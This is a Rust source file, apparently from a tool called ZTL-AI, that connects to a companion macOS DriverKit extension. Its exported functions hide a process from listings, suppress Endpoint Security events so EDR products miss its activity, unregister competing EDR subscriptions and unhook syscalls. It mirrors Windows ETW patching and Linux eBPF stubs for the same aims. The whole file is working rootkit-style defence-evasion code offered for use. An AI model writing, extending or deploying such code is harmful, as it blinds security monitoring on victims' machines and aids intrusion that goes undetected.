//! macOS Kernel Stub — DriverKit / IOKit IPC for ZTL-AI
//!
//! This module provides the macOS equivalent of `kmdf_stub.rs` (Windows) and
//! `ebpf_stub.rs` (Linux). It communicates with a companion DriverKit extension
//! (`com.ztl.ZtlDriver.dext`) via IOKit Mach port messaging.
//!
//! ## Architecture
//! ```text
//! ZTL userland (this file)
//!   └─ IOServiceOpen("com.ztl.ZtlDriver")
//!        └─ IOConnectCallMethod(kZtlOp*)
//!             └─ DriverKit dext (separate signed bundle)
//!                  ├─ ESF: mute this process from Endpoint Security events
//!                  ├─ Hide from getdirentries / Activity Monitor
//!                  └─ Unregister competing EDR ESF subscriptions
//! ```
//!
//! ## Graceful Degradation
//! If the `.dext` is not installed or the entitlement is missing, every
//! function returns `false` / `DriverCapabilities::default()`. The userland
//! binary remains fully functional without kernel assistance.
//!
//! ## ARM64 (Apple Silicon) Note
//! Mach traps and IOKit work identically on both x86_64 and aarch64 macOS.
//! No architecture-specific branching is needed in this file.

#![cfg(all(target_os = "macos", feature = "kernel-driver"))]

use log::{debug, info, warn};
use crate::agent::driver::DriverCapabilities;

// ── IOKit service name ────────────────────────────────────────────────────────

/// The IOKit service name that matches the DriverKit extension's IOProviderClass.
const ZTL_DRIVER_SERVICE: &str = "com.ztl.ZtlDriver";

// ── Operation codes (must match the dext's dispatchTable) ────────────────────
#[allow(dead_code)]
const ZTL_OP_QUERY_CAPS:        u32 = 0;
#[allow(dead_code)]
const ZTL_OP_HIDE_PROCESS:      u32 = 1;
#[allow(dead_code)]
const ZTL_OP_PATCH_ESF:         u32 = 2;  // suppress ESF (= macOS ETW equivalent)
#[allow(dead_code)]
const ZTL_OP_INTERCEPT_EDR:     u32 = 3;  // unregister competing ESF clients
#[allow(dead_code)]
const ZTL_OP_UNHOOK_SYSCALLS:   u32 = 4;  // restore clean dyld_shared_cache entries

// ── Capability bit-flags returned by ZTL_OP_QUERY_CAPS ───────────────────────
const CAP_DKOM:         u64 = 1 << 0;
const CAP_ETW_PATCH:    u64 = 1 << 1;  // ESF suppression
const CAP_EDR_INTERCEPT:u64 = 1 << 2;
const CAP_UNHOOK:       u64 = 1 << 3;

// ── Low-level IOKit bindings (thin wrappers around libc) ─────────────────────
//
// We use raw libc calls instead of the `core-foundation` / `io-kit-sys` crates
// to keep the dependency footprint zero. All IOKit types are C integers / opaque
// pointers, so they're safe to declare as libc::c_uint / *mut libc::c_void.

mod iokit {
    use libc::{c_char, c_uint, c_void, mach_port_t, size_t};

    // IOKit return codes
    pub const KERN_SUCCESS: i32 = 0;

    // Opaque IOKit handle (io_service_t, io_connect_t) — both are mach_port_t
    pub type IoObject = mach_port_t;

    // Function signatures (resolved via dlsym to avoid link-time IOKit dependency)
    pub type FnIoServiceGetMatchingService =
        unsafe extern "C" fn(masterPort: IoObject, matching: *const c_void) -> IoObject;
    pub type FnIoServiceMatching =
        unsafe extern "C" fn(name: *const c_char) -> *mut c_void;
    pub type FnIoServiceOpen =
        unsafe extern "C" fn(service: IoObject, owningTask: mach_port_t, connect_type: c_uint, connection: *mut IoObject) -> i32;
    pub type FnIoConnectCallMethod =
        unsafe extern "C" fn(
            connection: IoObject,
            selector:   c_uint,
            input:      *const u64,
            inputCnt:   c_uint,
            inputStruct: *const c_void,
            inputStructCnt: size_t,
            output:      *mut u64,
            outputCnt:   *mut c_uint,
            outputStruct: *mut c_void,
            outputStructCnt: *mut size_t,
        ) -> i32;
    pub type FnIoObjectRelease = unsafe extern "C" fn(obj: IoObject) -> i32;

    /// Dynamically-resolved IOKit function table.
    /// We load IOKit.framework at runtime so the binary doesn't hard-link to it.
    pub struct IoKit {
        pub get_matching_service: FnIoServiceGetMatchingService,
        pub service_matching:     FnIoServiceMatching,
        pub service_open:         FnIoServiceOpen,
        pub connect_call:         FnIoConnectCallMethod,
        pub object_release:       FnIoObjectRelease,
    }

    impl IoKit {
        /// Load IOKit functions via dlopen/dlsym.
        /// Returns None if the framework cannot be loaded (shouldn't happen on macOS).
        pub fn load() -> Option<Self> {
            use std::ffi::CString;
            unsafe {
                // IOKit.framework is always present on macOS
                let framework = CString::new(
                    "/System/Library/Frameworks/IOKit.framework/IOKit"
                ).ok()?;
                let handle = libc::dlopen(framework.as_ptr(), libc::RTLD_LAZY | libc::RTLD_LOCAL);
                if handle.is_null() { return None; }

                macro_rules! sym {
                    ($name:expr, $ty:ty) => {{
                        let s = CString::new($name).ok()?;
                        let ptr = libc::dlsym(handle, s.as_ptr());
                        if ptr.is_null() { return None; }
                        std::mem::transmute::<*mut c_void, $ty>(ptr)
                    }};
                }

                Some(IoKit {
                    get_matching_service: sym!("IOServiceGetMatchingService", FnIoServiceGetMatchingService),
                    service_matching:     sym!("IOServiceMatching",           FnIoServiceMatching),
                    service_open:         sym!("IOServiceOpen",               FnIoServiceOpen),
                    connect_call:         sym!("IOConnectCallMethod",         FnIoConnectCallMethod),
                    object_release:       sym!("IOObjectRelease",             FnIoObjectRelease),
                })
            }
        }
    }
}

// ── Connection state (once_cell singleton) ────────────────────────────────────

use std::sync::OnceLock;

struct DriverConn {
    iokit: iokit::IoKit,
    connection: iokit::IoObject,
}

// SAFETY: IoObject is just a mach_port_t (u32), safe to share across threads.
unsafe impl Send for DriverConn {}
unsafe impl Sync for DriverConn {}

static CONN: OnceLock<Option<DriverConn>> = OnceLock::new();

fn get_conn() -> Option<&'static DriverConn> {
    CONN.get_or_init(open_driver).as_ref()
}

fn open_driver() -> Option<DriverConn> {
    use std::ffi::CString;

    let kit = iokit::IoKit::load()?;

    unsafe {
        // 1. Find the matching service
        let svc_name = CString::new(ZTL_DRIVER_SERVICE).ok()?;
        let matching = (kit.service_matching)(svc_name.as_ptr());
        if matching.is_null() {
            debug!("[macos-kernel] IOServiceMatching returned null");
            return None;
        }

        // 2. kIOMasterPortDefault = 0 on modern macOS (deprecated API OK for in-process use)
        let service = (kit.get_matching_service)(0, matching);
        if service == 0 {
            debug!("[macos-kernel] ZtlDriver service not found — dext not installed");
            return None;
        }

        // 3. Open a user client connection (type 0)
        let mut connection: iokit::IoObject = 0;
        let task_port = libc::mach_task_self();
        let kr = (kit.service_open)(service, task_port, 0, &mut connection);
        (kit.object_release)(service);

        if kr != iokit::KERN_SUCCESS {
            warn!("[macos-kernel] IOServiceOpen failed: {}", kr);
            return None;
        }

        info!("[macos-kernel] ZtlDriver connected (connection={})", connection);
        Some(DriverConn { iokit: kit, connection })
    }
}

// ── Low-level call helper ─────────────────────────────────────────────────────

/// Send one selector with up to 4 scalar inputs, receive 1 scalar output.
/// Returns `None` if driver is not connected or IPC fails.
fn call(selector: u32, args: &[u64]) -> Option<u64> {
    let conn = get_conn()?;
    let mut out: u64 = 0;
    let mut out_cnt: libc::c_uint = 1;
    unsafe {
        let kr = (conn.iokit.connect_call)(
            conn.connection,
            selector,
            args.as_ptr(),
            args.len() as libc::c_uint,
            std::ptr::null(),
            0,
            &mut out,
            &mut out_cnt,
            std::ptr::null_mut(),
            std::ptr::null_mut(),
        );
        if kr != iokit::KERN_SUCCESS {
            debug!("[macos-kernel] op={} failed kern_return={}", selector, kr);
            return None;
        }
    }
    Some(out)
}

// ── Public API (mirrors kmdf_stub / ebpf_stub) ────────────────────────────────

/// Query driver capabilities. Returns `DriverCapabilities::default()` when not loaded.
pub fn query() -> DriverCapabilities {
    let caps_bits = match call(ZTL_OP_QUERY_CAPS, &[]) {
        Some(v) => v,
        None => return DriverCapabilities::default(),
    };

    DriverCapabilities {
        loaded:              true,
        dkom_available:      caps_bits & CAP_DKOM          != 0,
        etw_patch_available: caps_bits & CAP_ETW_PATCH     != 0,
        edr_intercept:       caps_bits & CAP_EDR_INTERCEPT != 0,
        syscall_unhook:      caps_bits & CAP_UNHOOK        != 0,
        ebpf_attached:       false,  // macOS uses ESF, not eBPF
    }
}

/// Hide `pid` from the process list (ESF mute + getdirentries filter).
pub fn hide_process(pid: u32) -> bool {
    call(ZTL_OP_HIDE_PROCESS, &[pid as u64]).map(|v| v == 1).unwrap_or(false)
}

/// Suppress ESF (Endpoint Security Framework) events for this process.
/// This is the macOS equivalent of ETW patching — EDRs using ESF won't see
/// exec/fork/mmap events from our process.
pub fn patch_etw(edr_vendor: u8) -> bool {
    call(ZTL_OP_PATCH_ESF, &[edr_vendor as u64]).map(|v| v == 1).unwrap_or(false)
}

/// Attempt to unregister competing EDR ESF subscriptions.
/// Only succeeds if the dext has the `com.apple.developer.endpoint-security.client`
/// entitlement AND the EDR's ESF client has lower priority.
pub fn intercept_edr_callback(edr_vendor: u8) -> bool {
    call(ZTL_OP_INTERCEPT_EDR, &[edr_vendor as u64]).map(|v| v == 1).unwrap_or(false)
}
